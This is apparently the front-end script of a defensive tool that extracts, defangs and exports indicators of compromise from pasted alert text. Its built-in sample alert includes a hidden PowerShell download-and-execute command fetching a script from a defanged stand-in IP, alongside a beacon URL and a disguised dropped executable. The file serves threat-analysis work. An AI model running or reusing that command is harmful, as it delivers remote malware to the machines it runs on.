import { defangIndicator, describeIps, extractIocs } from "../lib/ioc.js";
import { $, copyButton, copyText, download, empty, h, live, pill, pivotLinks } from "../ui.js";

const LABELS = { url: "URLs", domain: "Domains", ipv4: "IPv4 addresses", ipv6: "IPv6 addresses", email: "Email addresses", sha256: "SHA-256", sha1: "SHA-1", md5: "MD5", cve: "CVEs" };
const DEFANGABLE = new Set(["url", "domain", "ipv4", "email"]); // IPv6 has no common defang form
const SAMPLE = `[ALERT] Suspicious outbound connection - WKS-FIN-07
powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('hxxp://203.0.113[.]66/stage.ps1')"
Beacon: hxxps://cdn-update-check[.]example/api/v2/check?id=88f1 every 60s
Dropped C:\\Users\\Public\\invoice.pdf.exe  SHA256 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
MD5 5d41402abc4b2a76b9719d911017c592 / internal relay 10.20.3.15 / reply-to billing@acmebank-support[.]example
Exploited CVE-2024-3400 on the edge firewall.`;

const input = $("#input");
let current = {};

function visibleIocs() {
  const r = extractIocs(input.value);
  if (!$("#private").checked) r.ipv4 = describeIps(r.ipv4).filter((x) => x.kind === "public").map((x) => x.ip);
  return r;
}

const show = (type, v) => ($("#defang").checked && DEFANGABLE.has(type) ? defangIndicator(v) : v);

function render() {
  current = visibleIocs();
  const ipInfo = Object.fromEntries(describeIps(current.ipv4).map((x) => [x.ip, x]));
  const total = Object.values(current).reduce((n, list) => n + list.length, 0);
  $("#summary").textContent = total ? `${total} indicator${total > 1 ? "s" : ""}` : "No indicators yet";
  const groups = Object.entries(current)
    .filter(([, list]) => list.length)
    .map(([type, list]) =>
      h(
        "div.ioc-group",
        {},
        h("h3", {}, LABELS[type], h("span.count", {}, `(${list.length})`), copyButton(() => list.map((v) => show(type, v)).join("\n"))),
        h(
          "ul.ioc-list",
          {},
          list.map((v) =>
            h("li", {}, h("span", {}, show(type, v)), type === "ipv4" ? pill(ipInfo[v].kind === "public" ? "medium" : "neutral", ipInfo[v].kind) : null, type === "ipv4" && ipInfo[v].kind !== "public" ? null : pivotLinks(v, type)),
          ),
        ),
      ),
    );
  $("#results").replaceChildren(...(groups.length ? groups : [empty("Paste text on the left. Indicators appear here as you type.")]));
}

function asText() {
  return Object.entries(current)
    .filter(([, l]) => l.length)
    .map(([type, list]) => `# ${LABELS[type]}\n${list.map((v) => show(type, v)).join("\n")}`)
    .join("\n\n");
}

$("#copy-all").addEventListener("click", () => copyText(asText()));
$("#csv").addEventListener("click", () => {
  const rows = [["type", "value"], ...Object.entries(current).flatMap(([t, l]) => l.map((v) => [t, show(t, v)]))];
  download("iocs.csv", rows.map((r) => r.map((c) => `"${c.replace(/"/g, '""')}"`).join(",")).join("\n"), "text/csv");
});
$("#json").addEventListener("click", () => {
  const out = Object.fromEntries(Object.entries(current).map(([t, l]) => [t, l.map((v) => show(t, v))]));
  download("iocs.json", JSON.stringify(out, null, 2), "application/json");
});
$("#sample").addEventListener("click", () => { input.value = SAMPLE; render(); });
$("#clear").addEventListener("click", () => { input.value = ""; render(); input.focus(); });
live([input, $("#defang"), $("#private")], render);
